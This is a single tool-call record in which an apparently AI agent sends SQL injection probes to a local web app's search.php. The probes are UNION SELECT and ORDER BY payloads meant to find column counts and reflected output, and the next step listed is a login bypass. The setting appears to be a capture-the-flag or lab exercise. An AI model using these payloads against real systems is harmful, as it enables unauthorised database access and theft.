# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用URL编码空格重试ORDER BY与UNION SELECT探测列数及回显位

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察响应大小是否偏离372字节基线或出现SQL错误/回显内容","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:8080","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"error","max-body-size":4096,"method":"GET","paths":"/search.php?q=test'+ORDER+BY+1--+-\n/search.php?q=test'+ORDER+BY+2--+-\n/search.php?q=test'+ORDER+BY+3--+-\n/search.php?q=test'+UNION+SELECT+1,2,3--+-\n/search.php?q=test'+UNION+SELECT+NULL,NULL,NULL--+-","redirect-times":3,"regexp-match":"(?i)(error|warning|mysql|syntax|union|select|flag)","timeout":10},"human_readable_thought":"用URL编码空格重试ORDER BY与UNION SELECT探测列数及回显位","identifier":"search_union_sqli_encoded","next_movements":[{"id":"attempt_login_bypass","op":"doing"}]}
```

